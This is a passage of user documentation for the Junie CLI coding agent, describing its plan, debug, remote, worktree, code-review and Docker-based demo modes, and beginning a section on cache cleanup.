- Run the `/plan` slash command to toggle Plan mode. To start in Plan mode with your prompt submitted immediately,
  type `/plan <prompt>`, for example:

    ```
    > /plan refactor commands
    ```

- Use the `--plan` command-line flag to start Junie CLI directly in Plan mode. Combine it with `--prompt`
  to auto-submit a prompt in plan mode:

    ```bash
    junie --plan
    junie --prompt "Refactor the commands module" --plan
    ```

![](plan_mode_enabled.png){width="706"}

When Plan mode is active, the prompt area shows a corresponding indicator, and the agent's behavior changes to
plan-first.

> Plan mode applies to the next prompt you submit. After each submitted prompt, Junie CLI returns to the default
> mode, so press `Shift+Tab` or run `/plan` again if you want to keep planning.
>
> {style="note"}

## Review and refine the plan

After Junie CLI proposes a plan, the session pauses and waits for your input. The prompt area shows a set of actions
you can pick from:

- **Confirm and implement**: accept the plan and let Junie CLI proceed with the implementation using the agreed-upon
  scope and decisions.
- **View the entire plan** (`Ctrl+P`): open the dedicated plan view with the full design document.
- **Open `<plan-file>`**: open the saved plan file (Markdown) in your default editor or viewer.
- **Save the plan and stop**: keep the plan file on disk and end the session without implementing it.

![](plan_actions.png){width="706"}

You can iterate on the plan as many times as needed before implementation starts. This keeps course corrections
cheap — adjusting a plan is much faster than reverting code that does not match your intent.

## Plan view

Press `Ctrl+P` at any time during a plan-mode session to open the dedicated plan view. The plan view shows the
proposed design document split into tabs. The exact set of tabs depends on the task and may vary between sessions,
but typically you will see something like:

- **Requirements**: what the change should achieve: goals, scope, user stories, functional and non-functional
  requirements.
- **Technical design**: how the change is going to be implemented: the affected modules, key decisions,
  data flows, and trade-offs.
- **Testing**: the test strategy and specific test cases that will verify the implementation.
- **Delivery steps**: the concrete steps Junie CLI plans to take during implementation, in order.

Simple tasks may have fewer sections, while more complex tasks may include additional design sections alongside
the delivery steps.

![](plan_view_tabs.png){width="706"}

Use `Tab` or the arrow keys to switch between tabs. Press `Ctrl+P` again to return to the chat.

## Related documentation

- [Quickstart](Junie-CLI.md)
- [Slash commands reference](Slash-commands.md)

#### Debug mode

# Debug mode

<show-structure for="chapter" depth="3" />

<tldr>
  Slash command to switch to Debug mode: <code>/debug</code>
</tldr>

Debug mode turns Junie CLI into an AI debugging assistant. Instead of editing source code, Junie CLI launches or
attaches to a running program, manages breakpoints, inspects runtime state, and evaluates expressions in the
currently paused execution frame.

Use Debug mode for problems that are easier to investigate at runtime than by reading code — flaky behavior,
unexpected variable values, or tracking down where execution actually goes.

## How Debug mode works

In Debug mode, Junie CLI operates against a live debugger session connected to a JetBrains IDE. The agent uses a
specialized set of tools focused on runtime inspection and execution control rather than source code modification:

- **Session control:** Launch a new debug session, attach to an existing process, resume execution, or step through
  code (step over, step into, step out).
- **Breakpoint management:** Set line and exception breakpoints, remove existing ones, and list all active
  breakpoints in the project.
- **State inspection:** Inspect variables in the current scope, view the call stack for all threads, and switch
  between threads and frames.
- **Expression evaluation:** Evaluate expressions or code fragments in the context of the currently paused frame.

Junie CLI does not modify source code while in Debug mode unless you explicitly ask for a change that is compatible
with the current execution state.

### Example interactions

- _"Why is `x` null?"_ — Junie CLI inspects the current paused frame, retrieves the value of `x` and the surrounding
  context (call stack, related variables), and explains the state.
- _"Stop at line 42 in `Main.kt`."_ — Junie CLI sets a line breakpoint at the requested location.
- _"What is `list.size()`?"_ — Junie CLI evaluates the expression in the current frame and reports the result.

## Requirements

Debug mode is only useful when Junie CLI can talk to a debugger. Make sure the following is in place before
enabling Debug mode:

- Junie CLI is connected to a JetBrains IDE with debugging support. For details on the IDE integration, see
  [Junie CLI and JetBrains IDE integration](Junie-CLI-JetBrains-IDE-integration.md).
- The IDE has a debug session active, or you are ready to ask Junie to start or attach to one.

If no IDE with debugging support is connected when you try to enable Debug mode, Junie CLI reports that
"Debug mode requires an IDE with debugging support connected" and stays in the default mode.

## Enable Debug mode

To switch to Debug mode, run the `/debug` slash command in the Junie CLI prompt, or press `Shift+Tab` to cycle
through the modes (default → Plan → Debug):

```
> /debug
```

Running `/debug` again, or continuing the `Shift+Tab` cycle back to the default mode, disables Debug mode and
returns Junie CLI to the default mode.

> Debug mode applies to the next prompt you submit. After each submitted prompt, Junie CLI returns to the default
> mode, so re-enable Debug mode if you want to continue debugging.
>
> {style="note"}

## Related documentation

- [Junie CLI and JetBrains IDE integration](Junie-CLI-JetBrains-IDE-integration.md)
- [Using Junie in the terminal](Junie-CLI.md)
- [Slash commands reference](Slash-commands.md)

#### Remote mode

# Remote mode

<show-structure for="chapter" depth="3" />

<tldr>
  Slash command to switch to Remote mode: <code>/remote</code>
</tldr>

Remote mode lets you open your running Junie CLI session in a web browser and keep working on the same task from
another device. The Junie CLI process keeps running in your terminal — Remote mode adds a synchronized web UI on top
of it.

## How Remote mode works

When you start Remote mode, Junie CLI opens a secure tunnel to the Junie web app and streams the session into a
web UI:

- The CLI session continues to run in your terminal, on your machine.
- The web UI shows the same chat history, progress, interactive prompts, and task status.
- Anything you send from the web UI — prompts, replies to approval requests, plan refinements — is routed
  back to the same running session.

Both the terminal and the web UI work against a single shared session, so you can switch between them at any time
without losing context.

> Your machine must stay awake while a remote session is active. If the computer goes to sleep, the CLI process is
> suspended and the web UI cannot communicate with it until you wake the machine.
> {style="note"}

<!-- china:start -->## Requirements

Remote mode requires a Junie subscription:

- Sign in with your JetBrains Account, or
- Use a `JUNIE_API_KEY` access token.

[Bring Your Own Key (BYOK)](BYOK.md) on its own is not enough — Remote mode itself goes through the Junie service
and requires one of the two options above.

> Remote mode is not available when Junie CLI is signed in through **JetBrains AI Enterprise**. To use Remote
> Mode, sign in with your JetBrains Account or a `JUNIE_API_KEY` instead. See
> [Manage your account](Junie-CLI.md#manage-your-account).
> {style="warning"}
<!-- china:end -->
## Start a remote session

1. In Junie CLI, in a new or running session, run the `/remote` command.

    ```
    > /remote
    ```

2. On the **Remote mode** screen, select **Start Remote Session**.

    Junie CLI creates the tunnel and prints a confirmation message with the connection URL, for example
    `https://junie.jetbrains.com/remote/<session-id>`.

3. Open the printed URL in your browser. You can also open [`junie.jetbrains.com/remote`](https://junie.jetbrains.com/remote)
    and pick the session from the list.

    The web app connects to your running CLI session and replays the chat history. After that, the terminal and
    the browser stay in sync.

> Run `/remote` again to see the status of the active remote session, including connection state and the option to
> stop it.

## What you can do from the web UI

The web UI exposes the most common actions for continuing a task:

- Send a new prompt to the agent.
- Reply to interactive requests (approve or decline an action, answer a question, pick an option).
- Cancel the current task.
- Continue the task after the step limit is reached.
- Toggle [brave mode](Junie-CLI.md#brave-mode).
- Refine a proposed plan in [plan mode](Junie-CLI-Plan-Mode.md), or confirm a plan and ask the agent to
  implement it.

## Limitations

The web UI is intentionally narrower than the terminal. It is built to keep working on an existing CLI session,
not to fully replace the terminal:

- Slash commands such as `/new`, `/history`, `/account`, `/model`, `/usage`, `/ide`, `/mcp`, `/quit`, and custom
  slash commands are available only in the terminal.
- Shell commands invoked with `!` in the prompt are terminal-only.
- File and folder picking with `@` is not available in the web UI.
- Drag-and-drop of files and images is not available in the web UI.
- Prompt history search (`Ctrl+R`) and the session transcript view (`Ctrl+O`) are terminal-only.
- Only one web client can be connected to a remote session at a time. Opening the URL from another tab or device
  takes over the connection from the previous client.

If you need any of these features, switch back to the terminal — the session is the same, and your changes from
the web UI are already there.

## Stop a remote session

To stop sharing the current session with the web app:

1. Run `/remote` in the terminal.
2. On the status screen, select **Stop Remote Session**.

Stopping a remote session does not affect the underlying CLI session — you can continue working in the terminal
or start a new remote session later.

## Related documentation

- [Using Junie in the terminal](Junie-CLI.md)
- [Slash commands reference](Slash-commands.md)
- [Quickstart](Junie-CLI.md)

#### Parallel sessions and worktrees

# Parallel sessions and worktrees

<show-structure for="chapter" depth="3" />

<tldr>
  Start another live session with <code>/new</code>, switch sessions with <code>/history</code>, and isolate file changes with <code>/worktree</code>.
</tldr>

Junie can keep multiple live sessions in one interactive terminal. You can start another task, let existing
sessions continue in the background, and switch back to them later without losing their scrollback or current state.

Parallel sessions share the file system of the project or worktree they are running in. When you want several sessions
to make code changes at the same time, use [Git worktrees](https://git-scm.com/docs/git-worktree) so each task works in
its own checkout.

## Start another session

Use `/new` when you want to start another task without quitting the current Junie instance. The current session stays
live in the background, and Junie opens a new interactive session.

To start with text already in the prompt, add it after the command:

```text
/new update the tests for the payment flow
```

Use this workflow when you need to keep one task available while you investigate or work on another one:

1. Start a task in Junie.
2. Run `/new` or `/new <prompt>` to open another live session.
3. Work in the new session while the previous live session stays available in Task history.
4. Use `/history` to switch between live sessions when you need to return to another task.

## Switch with Task history

Run `/history` to open **Task history**. It lists live sessions from the current Junie instance together with saved
sessions from previous runs. Start typing to search the task list, select a row to open that session, press `Ctrl+X` or
`Delete` to remove a saved session, or press `Esc` to return to the current session.

When sessions exist across multiple project directories, Task history defaults to **Current project** and displays tab
counts for **Current project** and **All sessions**. Press `Tab`, `Shift+Tab`, or the left/right arrow keys (when the
search input is empty) to switch tabs. The text search box filters on top of whichever scope is active.

Each row shows the task name, the directory name (on **All sessions**), task count, disk size, start date and time,
and live status or last activity time. A bottom preview strip displays full session metadata and the latest
prompt/outcome summary for the selected row.

| Status | Meaning |
|--------|---------|
| `Working…` | The session is currently running a task. |
| `Awaiting input` | The session is waiting for your reply, approval, or another interactive choice. |
| `Ready` | The current foreground session is idle and ready to continue. |
| Relative time, such as `5m ago` | The row is a saved session or an idle session that is not currently in the foreground. |
{width="706"}

Switching to a live session does not restart it. Junie brings that session to the foreground with its existing
conversation and terminal output preserved.

### Cross-process sessions

Task history can also show live sessions that are open in another Junie instance. These rows are dimmed and cannot
be opened from the current instance.

To continue one of those sessions, switch to the terminal where that Junie instance is running. This prevents two
terminal UIs from controlling the same live session at the same time.

## Use worktrees to isolate file changes

Parallel sessions do not isolate files by themselves. If two sessions work in the same project directory, they can edit
the same files and overwrite each other's changes. For simultaneous code changes, give each task its own Git worktree.

A Git worktree is a linked checkout of the same repository in a separate directory. Each worktree has its own working
tree and index, so different branches can be checked out simultaneously.

### The `/worktree` command

Run `/worktree` to open the worktree menu. From there you can:

- **Switch to an existing worktree**: select one of the worktrees already created for this repository.
- **Create a new worktree**: Junie creates a new Git worktree with a predefined name, such as
  `<project>-junie-wt-01`, `<project>-junie-wt-02`, and so on, as a sibling directory of your project.
- **Switch back to the original project**: return to the main working directory.

After switching, Junie resets the current session state for the new worktree. Use `/worktree` before starting a new
task or at the beginning of a new live session.

### Safe parallel-work workflow

1. Start a separate live session with `/new`.
2. In that session, run `/worktree` and switch to an existing worktree or create a new one.
3. Ask Junie to create or switch to the branch for that task.
4. Work on the task in that worktree while other sessions use their own directories.
5. Use `/history` to switch between the live sessions.

If you often work this way, pre-create a few worktrees so build caches are ready before you start parallel tasks.

### Transferring uncommitted changes

If the current working directory has uncommitted changes when you create a new worktree, Junie asks whether to move
them to the target workspace or start clean:

- **Transfer changes to workspace**: Junie uses `git stash` to move uncommitted changes from the source directory to
  the target worktree.
- **Start with a clean workspace**: the target worktree starts with no uncommitted changes.

If the stash cannot be applied cleanly, for example because of conflicts, Junie reports the issue and leaves the
changes in the stash so you can resolve them manually.


## Limitations

- Worktree support requires a git repository. It is not available for projects that are not tracked by git.
- Worktree directories are created as siblings of the project directory, for example `../my-project-junie-wt-01`. Make
  sure the parent directory is writable.

#### Code review agent

# Code review agent

<show-structure for="chapter" depth="3" />

<tldr>Slash command to invoke local code review: <code>/review</code></tldr>

Junie's code review feature uses a tailored subagent with optimized resource consumption for code review tasks:
instead of running a full agent session, it uses a more focused system prompt and a subset of read-only tools,
focusing on the changed lines of code.

> Local code review can only be run on projects in Git repositories.
> {style="note"}

Use local code review when you want to get a quick sanity check before opening a pull request,
review your own changes after a long coding session, or review your current branch against `main`.


## How it works

To run a local review of code changes, Junie CLI:

* **Loads the relevant code diff** according to the user-defined request scope.
* **Uses a focused prompt and toolset**: the agent can open files and search the project to understand context, but it never edits files, runs builds or tests, creates files, or commits and pushes changes.
* **Follows your guidelines and skills**: the agent reads project guidelines and any code-review-related [agent skills](Agent-Skills.md) and applies their instructions.
* **Supports follow-ups**: the review runs as its own session that can be resumed, so you can ask follow-up questions such as *"Is the fix I just pushed good enough?"* without re-explaining the context.


## Usage

### Standard checks

When you invoke the `/review` slash command without an argument, Junie CLI detects the Git state of your project and opens a wizard with available review targets:

- **Changes compared to main**: compares your current branch against `main`. Shown only when a `main` branch exists and you are not currently on it.
- **Last commit**: reviews the changes introduced in the most recent commit.
- **Staged changes**: reviews what you have added to the index. Shown only when the index is not empty.
- **Unstaged changes**: reviews the code you have modified but not yet committed.

The wizard also has a text field below the list for any other target, so the offered options are a shortcut rather than a limit.

![](review_wizard.png){width="706" border-effect="line"}

### Specific revisions

You can name a commit, a branch to compare the current branch against, a revision range, or how many of the most
recent commits to review right after the command:

```console
/review a1b2c3d
/review release
/review origin/main..HEAD
/review the last 2 commits
```

Junie CLI asks a lightweight model to work out the target from your text and starts the review without showing the
wizard. Staged and unstaged changes can be named the same way, for example `/review my staged changes`. If the
target is unclear, Junie CLI asks you to pick one or type a target.

### Custom instructions

You can scope the review to a specific concern or set of changes by adding plain-text instructions after the command:

```console
/review focusing on performance and memory leaks
```

```console
/review check the error handling in the new parser
```

Junie CLI will prioritize your instructions while still performing its standard review checks.

## Navigating review results

Junie CLI presents the findings in a dedicated review screen where you can:

* Browse the list of suggestions grouped by file.
* View the relevant code context for each of the suggestions.
* Accept or dismiss suggestions one by one, or select several suggestions and accept or dismiss them at once.

Critical findings, such as security vulnerabilities, crashes, data loss, or correctness issues that break functionality,
are prefixed with a `[CRITICAL]` label. When a fix is simple and safe, Junie CLI includes a ready-to-apply code suggestion.

Closing the review screen finishes the review and returns you to the task screen, keeping the review as part of the same
session history.

## Also available in

- **Headless mode**: Use the `--review` flag with the `junie` command in your terminal. You can optionally provide
  a natural language description to guide the review.

  ```console
  # Review current changes in the repository
  junie --review
  
  # Review changes with specific instructions
  junie --review "Check for potential null pointer exceptions in the new logic"
  
  # Compare with a specific branch
  junie --review "Compare my changes with the develop branch"
  ```
- **GitHub CI/CD pipelines**: To trigger Junie's code review agent on opened or updated GitHub pull requests, use the
  [Junie GitHub Action](Junie-on-GitHub.md) for automated code reviews.
  See the [cookbook](Automated-code-reviews.md) for details.

#### Demo agent

# Demo agent

<show-structure for="chapter" depth="3" />

<tldr>Slash command to invoke the demo agent: <code>/demo</code></tldr>

The `/demo` command asks Junie CLI to build and launch your app in a disposable
VM, then interact with its UI to demonstrate a feature or change. It produces
a Markdown answer, screenshots, a screen recording, and an
[HTML report](#output-artifacts).

## Prerequisites

`/demo` requires:

* **Docker running on your machine.** This is the most important prerequisite —
  the demo VM is a Docker container, and `/demo` will not start without a
  working Docker daemon. If `docker ps` doesn't work in your terminal,
  `/demo` won't work either. Start Docker Desktop before running `/demo`.
  Junie checks this before a run starts and tells you right away rather than
  failing halfway through, on every path that can launch a demo.
* **Access to a model with Computer Use support.** **GPT‑5.6 SOL, GPT‑6 Astra,
  GPT‑5.5, and GPT‑5.4** are supported. If your active model is supported and
  available, `/demo` keeps it. Otherwise, it picks the first available model
  in that order, preferring GPT‑5.6 SOL. If none are available, `/demo`
  refuses to start and shows the supported list. See
  [Junie CLI Model selection](Junie-CLI-Model-selection.md).
* **A demo VM image** at `.junie/vms/<name>/Dockerfile`, layered on top of
  the base image `registry.jetbrains.team/p/junie-cli/containers/demo-base:2`.
  The base is Debian bookworm and ships Chromium, Node.js, xterm, ffmpeg,
  xdotool, screenshot tooling and a headless Xvfb desktop with a window
  manager — everything Computer Use needs to drive a desktop or web app.
  When `/demo` runs in a project that has no VM template, Junie seeds a
  starter one for you — see [First-run setup](#first-run-setup).
  Add the runtimes your app needs on top, as shown in
  [Customizing the demo](#customizing-the-demo).

## Quick start

You have two ways to set up `/demo` for a project: **author the files by
hand** as shown below, or **skip authoring** and let `/demo` create
starter versions for you (see [First-run setup](#first-run-setup)).

For projects that need anything beyond "open a browser at localhost", you'll
typically set up three things in your repo:

1. **A custom image on top of `demo-base`.** Create
   `.junie/vms/<your-vm>/Dockerfile` that starts with
   `FROM registry.jetbrains.team/p/junie-cli/containers/demo-base:2` and adds
   the runtimes your app needs (JDK, Node, Python, system packages…). The
   base already handles the display stack — don't reinstall it.

   Node example:

   ```dockerfile
   # .junie/vms/node-vm/Dockerfile
   FROM registry.jetbrains.team/p/junie-cli/containers/demo-base:2
   RUN apt-get update && apt-get install -y --no-install-recommends nodejs npm
   ```

   Python example:

   ```dockerfile
   # .junie/vms/python-vm/Dockerfile
   FROM registry.jetbrains.team/p/junie-cli/containers/demo-base:2
   RUN apt-get update && apt-get install -y --no-install-recommends python3 python3-pip
   ```

2. **Mounts (optional).** The project root is always mounted at `/workspace`
   automatically — you don't need to configure that. For extra bind mounts
   (host credentials, fixture data, prebuilt artifacts on the host), create
   a text file at `.junie/vms/<your-vm>/mounts` (no extension, **not a
   directory**) with one mount per line:

   ```text
   # <hostPath>:<guestPath>[:ro|:rw]
   # $HOME and ${HOME} are expanded from the environment.
   # Lines starting with # are ignored.
   $HOME/.config/my-app:/root/.config/my-app:ro
   /tmp/my-fixtures:/workspace/fixtures
   ```

   Missing host paths are skipped with a warning — Junie won't refuse to
   start the VM because of a stale mount line.

3. **A `.junie/demo.md` file** telling the agent which VM to use and how to
   build/launch the app. The **`vm:` value must match the subdirectory name
   you created in step 1** — that's how Junie binds the file to your
   Dockerfile.

   Node project — `vm: node-vm` matches `.junie/vms/node-vm/`:

   ```markdown
   # My web app

   vm: node-vm

   ## Build inside the VM
       npm install && npm run build

   ## Launch
       npm run start &
       # ready when http://localhost:3000 responds 200
   ```

   Python project — `vm: python-vm` matches `.junie/vms/python-vm/`:

   ```markdown
   # My Python app

   vm: python-vm

   ## Build inside the VM
       pip install -r requirements.txt

   ## Launch
       python app.py &
       # ready when http://localhost:5000 responds 200
   ```

   Shortcut: if you only ever need one VM, you can skip the subdirectory and
   put the Dockerfile straight at `.junie/vms/Dockerfile`. Then reference it
   in `.junie/demo.md` as `vm: default`.

Now `/demo` will pick up your custom image, mounts, and launch instructions
automatically.

## Basic usage

The command never starts a demo straight away — it always opens the picker:

```text
/demo
```

### Choosing what to demo

Junie asks **what you would like it to demo** and offers a short list of scopes
to choose from, with a text field right below it for
[describing the demo yourself](#describing-the-demo-yourself) (navigate with
the arrow keys, <kbd>Enter</kbd> to pick, <kbd>Esc</kbd> to cancel):

* **Changes of this branch (vs `origin/main`)** — everything the current
  branch adds on top of the default branch, including changes you haven't
  committed yet. The ref in the label is the default branch Junie resolved
  for your repository (`origin/main`, `origin/master`, `main`, or `master`).
* **Changes from this session** — the messages you exchanged, the files Junie
  touched, the task it just finished. You don't have to repeat what was done;
  the demo agent already sees it.
* **Uncommitted changes** — your working tree compared to `HEAD`. Files that
  aren't tracked by git yet are picked up too.
* **Last commit** — the last commit compared to its parent.
* **Smoke test — find anything broken** — Junie drives the app's main flows
  looking for breakage and reports what works and what doesn't.

The list adapts to your project: the branch scope only shows up when you're
not on the default branch, **Uncommitted changes** only when the working tree
is dirty, **Last commit** only when there is a commit to compare against.
Outside a git repository (or when git isn't installed) you get the session
scope and the smoke test.

For the three git scopes the **diff is the specification of the demo**: Junie
reads it first, lists every user-visible change in it, and demonstrates them
one by one instead of stopping at the first one. This is the most common way
to use `/demo`: you've just had Junie implement or fix something, and you
want to *see* it working before you commit — type `/demo`, hit
<kbd>Enter</kbd>, and pick the scope that matches what you want to see.

### Describing the demo yourself

None of the scopes has to fit: the picker always has a free‑form field below
the list. Press <kbd>↓</kbd> past the last scope to get into it (or type the
request right after `/demo` to land in it directly), and type what you want to
see in plain natural language:

```text
show the new dark-theme toggle in Settings
open the search dialog and find 'TODO'
log in as user@example.com and open the profile page
```

<kbd>Enter</kbd> starts the run, <kbd>↑</kbd> takes you back to the list of
scopes, <kbd>Esc</kbd> cancels. The request is passed to the demo agent
verbatim, so the more concrete it is, the tighter the demo. Such a request is
treated as self‑contained — Junie won't go hunting through git history to find
unrelated context.

### Demoing a specific feature from scratch

When you want a demo of an existing feature (not a recent change), name the
feature explicitly in the same text field:

```text
the file-tree drag-and-drop in the sidebar
```

Junie will resolve how to reach it (menu item, hotkey, URL, etc.) and walk
through it.

## What happens when you run `/demo`

A `/demo` run goes through four phases. Knowing the phases helps you interpret
what's on screen at any moment.

### 1. Plan

Before any VM starts, Junie writes a short **visible demo plan** —
an ordered list of user‑visible milestones, e.g.:

```text
1. Launch the app — main window shows the file tree.
2. Open Settings via the gear icon — Settings dialog appears.
3. Toggle "Dark theme" — UI re-renders in dark colors.
4. Close Settings — main window remains in dark mode.
```

When the run is scoped to a diff — one of the git scopes of the picker, or a
review-style request — Junie reads that diff before planning and turns every
user-visible change in it into a milestone, so the plan covers the whole
change set.

The plan is your contract with the agent. If a step looks wrong, interrupt
with <kbd>Esc</kbd> and adjust the request before the VM starts.

### 2. Build and launch

Junie:

1. (Optionally) builds artifacts on **your host machine** — but only if
   `.junie/demo.md` explicitly asks for it. By default nothing is built on the
   host.
2. Starts the VM (`vm_start`). Your project root is mounted at `/workspace`
   inside it.
3. Builds the project inside the VM (commands come from `.junie/demo.md`
   if present, otherwise Junie figures them out).
4. Launches the app in the background and waits for it to be ready
   (health endpoint, log line, or just a visual wait).

A blank screen right after `vm_start` is normal — the app hasn't started yet.

### 3. Demonstrate

Junie drives the running app via Computer Use: clicks, keystrokes,
screenshots. The TUI shows a `Working… esc to stop` indicator while the agent
is acting. Each action is followed by an automatic screenshot, so you'll see
the run progress step by step.

If a visual attempt fails 2–3 times and Junie can't figure out the next step
from the screen, it falls back to **targeted code lookups** (grep + open
file). This is allowed but rare — the primary source of truth is the running
app, not the source code.

### 4. Finish

Junie CLI shuts down the VM (`vm_stop`) and writes a structured Markdown report
that opens with a **Demo result** section: one ✅ / ⚠️ / ❌ bullet per
demonstrated behavior with a one-sentence verdict, and a final `Overall: ...`
line.

The screenshots, video, and HTML report from the run are saved alongside
the session — see [Output artifacts](#output-artifacts) for the exact paths.

## Stopping a demo

* Press <kbd>Esc</kbd> while the `Working…` indicator is visible to interrupt
  the agent. The VM is shut down cleanly.
* Asking to continue or retry starts a new independent attempt with a new
  recording.

## Output artifacts

Junie CLI saves each run in a separate directory under Junie home:

```text
~/.junie/sessions/<session-id>/demo/<run-id>/
├── screenshots/
│   └── shot_20260520_120005_000.png …
├── demo.mp4
├── demo-original.mp4
├── captions.vtt
└── report.html
```

Retries do not overwrite earlier runs. Each report covers only its own run.

* **`report.html`**: the request, Markdown answer, embedded video, and screenshots.
* **`demo.mp4`**: the screen recording with captions burned into the frame, so
  they stay visible wherever the file is played or shared, if the recorder
  started and stopped cleanly.
* **`demo-original.mp4`**: the recording as captured, without captions. Present
  only when captions were burned in.
* **`captions.vtt`**: the same captions as a WebVTT track, based on screenshot
  timestamps.
* **`screenshots/`**: PNG screenshots captured by Computer Use.

Share the entire run directory so the report's relative links work.
The Markdown answer is also in the session transcript, not in a separate artifact file.

Artifacts are not deleted automatically. To remove them, delete the session
directory under `~/.junie/sessions/`.

## Customizing the demo

`.junie/demo.md` tells the demo agent project‑specific build and launch
commands. Use it when 'how to start the app' isn't obvious from the source
tree. The [Quick start](#quick-start) above shows the basic structure; this
section lists the kinds of things you can usefully put inside.

Common things to put in `.junie/demo.md`:

* **`vm: <name>`** — required. The agent passes this value to `vm_start` as
  the template name, and the action fails if it's missing. The name must
  resolve to a Dockerfile under `.junie/vms/`: either a subdirectory
  (`.junie/vms/<name>/Dockerfile`) or the literal value `default` for the
  top-level `.junie/vms/Dockerfile`.
* The exact build command(s) to run inside the VM.
* The launch command — always background it (`&` or `nohup … &`).
* A health check Junie can wait on before interacting with the UI, e.g.
  `# ready when http://localhost:3000 responds 200`.
* A preflight check for services you run on the host yourself — inside the
  VM your host machine is reachable as `host.docker.internal`, so a line like
  `curl -sf http://host.docker.internal:9400/health` lets the demo fail fast
  when the backend isn't up.
* Test users the agent may log in with, and known quirks it should avoid.
  Never put secret values in `demo.md` — the file is committed; pass secrets
  to the VM through the template's `mounts` file instead.
* Whether the jar/binary should be built on the host first (and the exact
  `bash` command to do it — Junie will only run it if you explicitly ask).

## First-run setup

Before every run, `/demo` checks that your project has both halves of a
working configuration:

* a VM template — some `.junie/vms/<name>/Dockerfile`, and
* a launch command in `.junie/demo.md`.

If either is missing, the run won't start a real demo. Instead, Junie
creates whatever isn't there yet and asks how you want to proceed. This is
not a one-shot: a `demo.md` that was seeded and never touched counts as no
setup at all, so the prompt keeps coming back until you edit the file.
Junie never rewrites a file that already exists.

The Docker check runs first: if Docker isn't installed or the daemon isn't
reachable, `/demo` says so and no starter files are created yet.

In IDE and ACP clients, `/demo` reports the missing setup before entering
Demo Mode. Run `/demo-setup` (or `$demo-setup` in clients that invoke skills
with `$`) to fill in the starter files, then run `/demo` again.

Up to two files appear in your project:

### What gets seeded

* **`.junie/demo.md`** — the project-level guide that tells the demo agent
  which VM to use and how to launch your app. The file is free-form
  Markdown; the agent reads it as instructions before doing anything. Two
  things in it are essential:

    - **`vm:`**: the name of a subdirectory under `.junie/vms/`. The
      seeded file already has `vm: template-vm` wired up.
    - **The launch command**: how to start your app inside the VM. Goes
      under the `## Running inside the VM` section.

  Everything else is optional. Useful things to grow `demo.md` with later
  include: host-side build steps you want Junie to run, environment
  variables, test users, known quirks, or links to other docs.

* **`.junie/vms/template-vm/Dockerfile`** — the VM image. Extends
  `registry.jetbrains.team/p/junie-cli/containers/demo-base:2` — see
  [Prerequisites](#prerequisites) for what the base ships. Add the apt
  packages and language runtimes your app needs on top.

### Filling it in

Right after seeding, Junie shows you the two files and offers a choice
(navigate with the arrow keys, `enter` to pick):

* **Yes, fill them in for me** — Junie inspects your project (package
  manager, dev/start command, port, runtime version requirements, backing
  services, login walls, required tokens), asks you to confirm the resulting
  plan, and only then fills in `demo.md` and the `Dockerfile` — plus a
  `mounts` line when a host-side credential has to reach the VM. Review what
  it wrote, then re-run `/demo`.
* **No, I'll do it myself** — Junie leaves the seeded files untouched so you
  can edit them by hand.

You can also trigger the automatic fill-in later — ask Junie to "set up
`/demo`", or invoke the `demo-setup` skill with `$demo-setup`. Either way
Junie edits only `demo.md`, the VM `Dockerfile`, and — when a host credential
must reach the VM — the template's `mounts` file, and leaves the final review
and the real demo run to you.

### After editing

Once both files are filled in, re-run `/demo`. Junie will pick up the VM
template and start a real demo run. From then on your configuration is
treated as authoritative and Junie leaves it alone — the check is simply
whether `demo.md` still looks exactly like the file that was seeded. Edit
it in any way and it is yours; Junie stops asking and never second-guesses
what you wrote.

To go through the setup again, either ask Junie to "set up `/demo`", or
clear the configuration and re-run `/demo`: emptying `.junie/demo.md`
brings back the prompt while keeping your VM template, and deleting both
`.junie/vms/` and `.junie/demo.md` reseeds them from scratch.

> **Note:** the seeded `demo.md` carries explanatory HTML comments at the
> top describing what each section is for. Once your file is in good
> shape, delete those comments so the agent context isn't bloated by
> generator boilerplate it doesn't need.

If you'd rather author `.junie/demo.md` and the Dockerfile from scratch
without using the seeded starter, just create them yourself before the
first `/demo` run — the seed only fires when nothing is there.

## Multiple VM templates in one project

`.junie/vms/` is a directory — you can put **as many VM subdirectories
under it as you want**, each with its own Dockerfile (and optionally its
own `mounts` file). A typical layout for a project that ships several
VMs side by side:

```text
.junie/
├── demo.md
└── vms/
    ├── backend-vm/
    │   ├── Dockerfile
    │   └── mounts
    ├── frontend-vm/
    │   └── Dockerfile
    └── cli-vm/
        └── Dockerfile
```

All templates discovered under `.junie/vms/` are listed to the demo agent
on every `/demo` run, so it can pick the right one according to the
instructions in `.junie/demo.md`.

## Examples

### Verify a fix you just made

```text
> fix the bug where the search box loses focus after typing one character
…Junie edits files, runs tests…
> /demo
…pick "Changes from this session" (or "Uncommitted changes")
```

Junie picks up the change, opens the search box, types several characters,
and shows that focus stays.

### Demo a feature in a fresh repo

```text
> /demo
…press ↓ past the last scope to reach the text field
> open the project, run the example notebook, show the chart it produces
```

Useful for onboarding videos or PR descriptions.

### Compare a 'before / after' change

```text
> /demo
…press ↓ past the last scope to reach the text field
> show the old behavior, then the new behavior of the export button
```

If the session history doesn't contain a clear "before" state, Junie will
note that in the report instead of inventing one.

## Troubleshooting

**'Demo agent requires access to a model with computer use support…'**
: None of the supported models are available for your account:
GPT‑5.6 SOL, GPT‑6 Astra, GPT‑5.5, or GPT‑5.4. Check model availability via
[Junie CLI Model selection](Junie-CLI-Model-selection.md).

**The VM starts but the screen stays blank**
: Normal in the first few seconds after `vm_start`. If it persists, the app
probably failed to launch — check `.junie/demo.md` for the right build/launch
commands, or add a health check Junie can wait on.

**Junie keeps reading source files instead of clicking**
: This usually means the entry path (how to reach the feature) isn't obvious.
Describe the entry path yourself in the request field, for example
`open Settings via Cmd+, and toggle X`.

**`/demo` is disabled / greyed out**
: Either Docker isn't running, or no Computer Use model is available for
your account.

## Related

* [Slash commands](Slash-commands.md) — full list of slash commands.
* [Junie CLI Model selection](Junie-CLI-Model-selection.md) — picking a model
  that supports Computer Use.

#### Cache management

# Cache management

<show-structure for="chapter" depth="2" />

<tldr>
  <p>Show disk usage: <code>junie cache</code></p>
  <p>Preview cleanup: <code>junie cache clean --dry-run</code></p>
</tldr>

Over time, Junie CLI accumulates old versions, downloaded update archives, and logs. Use the `junie cache` command to
see how much disk space they take and remove the ones you no longer need. Junie CLI also prunes old data
automatically.

Saved sessions are your data, not cache. Junie CLI never deletes them unless you explicitly ask for it with
`--sessions` or enable the [`cacheAutoPruneSessions`](#configure-cleanup) setting.

<warning>
  <code>junie cache clean --sessions</code> permanently deletes old saved sessions without asking for confirmation.
  Deleted sessions cannot be resumed. Always preview the result with <code>--dry-run</code> first.
</warning>

## Check disk usage

```bash
junie cache
```

This command doesn't delete anything. It lists the cache items Junie CLI manages, grouped into categories, and shows
which items are kept and why:

